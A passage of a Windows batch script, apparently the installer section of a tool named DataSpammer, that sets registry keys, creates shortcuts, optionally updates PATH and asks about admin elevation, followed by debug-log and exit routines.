        set "RegPath=HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    )
    reg add "%RegPath%" /f >%destination%
    reg add "%RegPath%" /v "DisplayName" /d "DataSpammer" /f >%destination%
    reg add "%RegPath%" /v "DisplayVersion" /d "%current_script_version%" /f >%destination%
    reg add "%RegPath%" /v "InstallLocation" /t REG_SZ /d "%directoryfull%" /f >%destination%
    reg add "%RegPath%" /v "Publisher" /d "PIRANY1" /f >%destination%
    reg add "%RegPath%" /v "UninstallString" /d "%directoryfull%dataspammer%~x0 remove" /f >%destination%

    reg add "HKCU\Software\DataSpammer" /v Installed /t REG_DWORD /d 1 /f >%destination%
    reg add "HKCU\Software\DataSpammer" /v Version /t REG_SZ /d "%current_script_version%" /f >%destination%

    if defined startmenushortcut (
        set "sm_dir=%ProgramData%\Microsoft\Windows\Start Menu\Programs"
        call :ensure_writable "!sm_dir!" dir sm_dir "%AppData%\Microsoft\Windows\Start Menu\Programs"
        %powershell_short% -Command "$s=New-Object -ComObject WScript.Shell;$sc=$s.CreateShortcut('!sm_dir!\DataSpammer.lnk');$sc.TargetPath='%directoryfull%dataspammer%~x0';$sc.Save()"
        call :color _Green "Startmenu Shortcut created." okay
    ) >%destination%

    if defined desktopicon (
        call :ensure_writable "%USERPROFILE%\Desktop" dir
        set "targetShortcut=%USERPROFILE%\Desktop\DataSpammer.lnk"
        set "targetPath=%directoryfull%dataspammer%~x0"
        %powershell_short% -Command "$WshShell = New-Object -ComObject WScript.Shell; $Shortcut = $WshShell.CreateShortcut('%targetShortcut%'); $Shortcut.TargetPath = '%targetPath%'; $Shortcut.Save()"
    ) >%destination%

    if defined addpath (
        set "ds_path_dir=%directoryfull:~0,-1%"
        net session >nul 2>&1
        if !errorlevel!==0 (
            %powershell_short% -Command "$p=[Environment]::GetEnvironmentVariable('Path','Machine'); if($p -notlike '*!ds_path_dir!*'){[Environment]::SetEnvironmentVariable('Path',($p.TrimEnd(';')+';!ds_path_dir!'),'Machine')}" >%destination%
        ) else (
            %powershell_short% -Command "$p=[Environment]::GetEnvironmentVariable('Path','User'); if($p -notlike '*!ds_path_dir!*'){[Environment]::SetEnvironmentVariable('Path',($p.TrimEnd(';')+';!ds_path_dir!'),'User')}" >%destination%
        )
    )



:sys_main_installer_done
    %cls.debug%
    call :color _Cyan "Do you want the script to request admin rights?"
    call :color _Cyan "This is recommended and can help some features work properly."
    call :color _Cyan "If you don't have admin rights, it's best to choose "No"."
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Green "[1] Yes"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Red "[2] No"
    call :sys_lt 1
    echo:
    choice /C 12 /M "1/2:"
        set _erl=%errorlevel%
        if %_erl%==1 reg add "HKCU\Software\DataSpammer" /v "elevation" /t REG_SZ /d "pwsh" /f >nul && goto finish_installation
        if %_erl%==2 reg add "HKCU\Software\DataSpammer" /v "elevation" /t REG_SZ /d "off" /f >nul && goto finish_installation
    goto sys_main_installer_done


:finish_installation
    call :color _Green "Finished Installation." okay
    call :color _Green "Starting..." pending
    start %elevPath% cmd.exe /c ""%directoryfull%dataspammer%~x0""
    if /I not "%~dp0"=="%directoryfull%" (
        %erase_short% "%~dp0dataspammer%~x0" >%destination%
    )
    goto cancel


:portable_install
    reg add "HKCU\Software\DataSpammer" /v Installed /t REG_DWORD /d "1" /f
    reg add "HKCU\Software\DataSpammer" /v Version /t REG_SZ /d "%current_script_version%" /f
    reg add "HKCU\Software\DataSpammer" /v logging /t REG_SZ /d "1" /f
    reg add "HKCU\Software\DataSpammer" /v color /t REG_SZ /d "0F" /f
    call :color _Cyan "Is the Script in a directory that requires Administrative Privileges?"
    choice /C YN /M "(Y)es/(N)o"
        set _erl=%errorlevel%
        if %_erl%==1 reg add "HKCU\Software\DataSpammer" /v elevation /t REG_SZ /d "pwsh" /f
        if %_erl%==2 reg add "HKCU\Software\DataSpammer" /v elevation /t REG_SZ /d "off" /f
    set "elevPath=wt"    
    goto restart_script


:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: -------------------------------------------------Install.bat End ---------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------


:faststart_entry
    for /f "tokens=2 delims=[]" %%v in ('ver') do set CMD_VERSION=%%v
    if not defined username_script set "username_script=%username%"
    goto menu

:debuglog
    call :color _Green "Generating Debug Log..." pending
    set "dbg_dir=%USERPROFILE%\Documents\DataSpammerLog"
    call :ensure_writable "%dbg_dir%" dir dbg_dir "%LOCALAPPDATA%\DataSpammer\Logs"
    set "dbg_file=!dbg_dir!\DataSpammer_debug.log"
    (
        echo ==== DataSpammer Debug Log [%date% %time%] ====
        echo Version: %current_script_version% ^(%edition%^)
        echo Script Path: %~f0
        echo Compiled: %is_compiled%
        echo PowerShell: %powershell_location% ^(Major %PS_MAJOR%^)
        echo ElevPath: %elevPath%
        echo DevEnv: %dev_env%
        echo ---- Registry HKCU\Software\DataSpammer ----
        reg query "HKCU\Software\DataSpammer" 2>&1
    ) > "!dbg_file!"
    call :color _Green "Debug log written to: !dbg_file!" okay
    pause
    goto cancel

:cancel 
    :: Exit Script, compatible with NT
    EVENTCREATE /T INFORMATION /ID 200 /L APPLICATION /SO DataSpammer /D "DataSpammer Exiting %ERRORLEVEL%" >%destination%
    set EXIT_CODE=%ERRORLEVEL%
    if not "%~1"=="" set "EXIT_CODE=%~1"
    if "%EXIT_CODE%"=="" set EXIT_CODE=0
    if exist "%~dp0\server.exe" ("%~dp0\server.exe" send exit)
    if exist "%~dp0\dataspammer.lock" erase "%~dp0\dataspammer.lock" >nul 2>&1
    if defined lock_dir if exist "%lock_dir%dataspammer.lock" erase "%lock_dir%dataspammer.lock" >nul 2>&1
    endlocal
    popd
    exit %b_flag%%EXIT_CODE%

exit 

:: Leave empty line below ( for LF line ending check)
